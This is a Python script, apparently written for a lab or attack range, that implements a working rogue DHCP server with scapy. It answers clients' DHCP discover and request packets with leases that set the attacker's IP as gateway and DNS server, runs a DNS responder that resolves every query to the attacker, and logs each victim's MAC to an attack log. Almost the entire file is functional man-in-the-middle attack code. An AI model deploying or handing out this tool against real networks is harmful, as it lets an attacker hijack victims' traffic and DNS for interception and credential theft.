#!/usr/bin/env python3
import os
import sys
import time
import json
import socket
import threading
from datetime import datetime
from scapy.all import (
    Ether, IP, UDP, BOOTP, DHCP,
    sniff, sendp, get_if_hwaddr, conf
)

conf.verb = 0

def load_config(path="/etc/rogue-dhcp/config.env"):
    cfg = {}
    if os.path.exists(path):
        with open(path) as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#") and "=" in line:
                    k, v = line.split("=", 1)
                    cfg[k.strip()] = v.strip().strip('"').strip("'")
    return cfg

CFG = load_config()
IFACE = "eth0"
ROGUE_IP = CFG.get("ROGUE_SERVER_IP", "10.10.10.20")
ROGUE_GW = CFG.get("ROGUE_GATEWAY", "10.10.10.20")
ROGUE_DNS = CFG.get("ROGUE_DNS", "10.10.10.20")
OFFER_IP = CFG.get("ROGUE_OFFER_IP", "10.10.10.222")
NETMASK = CFG.get("NETMASK", "255.255.255.0")
LEASE_TIME = int(CFG.get("LEASE_TIME", "120"))
LOG_FILE = "/var/log/rogue_attack.log"

def log_event(event_type, client_mac, xid, offered_ip):
    entry = {
        "timestamp": datetime.utcnow().isoformat() + "Z",
        "epoch": round(time.time(), 4),
        "event": event_type,
        "client_mac": client_mac,
        "xid": hex(xid),
        "rogue_server_ip": ROGUE_IP,
        "offered_ip": offered_ip,
        "rogue_gw": ROGUE_GW,
        "rogue_dns": ROGUE_DNS,
    }
    line = json.dumps(entry)
    print(f"[ATTACK] {line}", flush=True)
    with open(LOG_FILE, "a") as f:
        f.write(line + "\n")

def start_rogue_dns():
    """Kurban corp.local sordugunda saldirgan IP'sini donduren basit UDP DNS yanitlayici"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        sock.bind((ROGUE_IP, 53))
    except Exception as e:
        print(f"[ATTACK-DNS] Port 53 bind uyarisi: {e}", flush=True)
        return
    ip_bytes = socket.inet_aton(ROGUE_IP)
    while True:
        try:
            data, addr = sock.recvfrom(512)
            if len(data) < 12:
                continue
            txid = data[:2]
            flags = b"\x81\x80"
            counts = b"\x00\x01\x00\x01\x00\x00\x00\x00"
            idx = 12
            while idx < len(data) and data[idx] != 0:
                idx += data[idx] + 1
            q_end = idx + 5
            question = data[12:q_end]
            answer = b"\xc0\x0c\x00\x01\x00\x01\x00\x00\x00\x3c\x00\x04" + ip_bytes
            sock.sendto(txid + flags + counts + question + answer, addr)
        except Exception:
            pass

def build_dhcp_reply(pkt, msg_type_num, src_mac):
    client_mac = pkt[Ether].src
    xid = pkt[BOOTP].xid
    chaddr = pkt[BOOTP].chaddr

    eth = Ether(src=src_mac, dst="ff:ff:ff:ff:ff:ff")
    ip = IP(src=ROGUE_IP, dst="255.255.255.255")
    udp = UDP(sport=67, dport=68)
    bootp = BOOTP(
        op=2,
        yiaddr=OFFER_IP,
        siaddr=ROGUE_IP,
        chaddr=chaddr,
        xid=xid,
        flags=0x8000,
    )
    dhcp_opts = [
        ("message-type", msg_type_num),
        ("server_id", ROGUE_IP),
        ("lease_time", LEASE_TIME),
        ("subnet_mask", NETMASK),
        ("router", ROGUE_GW),
        ("name_server", ROGUE_DNS),
        "end",
    ]
    return eth / ip / udp / bootp / DHCP(options=dhcp_opts)

def handle_packet(pkt, src_mac):
    if DHCP not in pkt or BOOTP not in pkt:
        return
    if pkt[BOOTP].op != 1:  # Sadece istemci istekleri (BOOTREQUEST)
        return

    msg_type = None
    requested_server = None
    for opt in pkt[DHCP].options:
        if isinstance(opt, tuple):
            if opt[0] == "message-type":
                msg_type = opt[1]
            elif opt[0] == "server_id":
                requested_server = opt[1]

    client_mac = pkt[Ether].src
    xid = pkt[BOOTP].xid

    if msg_type == 1:  # DHCPDISCOVER -> Hemen DHCPOFFER gonder
        offer = build_dhcp_reply(pkt, 2, src_mac)
        sendp(offer, iface=IFACE, verbose=False)
        log_event("ROGUE_OFFER_SENT", client_mac, xid, OFFER_IP)

    elif msg_type == 3:  # DHCPREQUEST
        if requested_server is None or requested_server == ROGUE_IP:
            ack = build_dhcp_reply(pkt, 5, src_mac)
            sendp(ack, iface=IFACE, verbose=False)
            log_event("ROGUE_ACK_SENT", client_mac, xid, OFFER_IP)

def main():
    src_mac = get_if_hwaddr(IFACE)
    print(f"[ATTACK] Rogue DHCP baslatildi | iface={IFACE} mac={src_mac} ip={ROGUE_IP} offer={OFFER_IP}", flush=True)
    dns_thread = threading.Thread(target=start_rogue_dns, daemon=True)
    dns_thread.start()
    sniff(iface=IFACE, lfilter=lambda p: UDP in p and (p[UDP].sport in (67, 68) or p[UDP].dport in (67, 68)), prn=lambda p: handle_packet(p, src_mac), store=0)

if __name__ == "__main__":
    main()
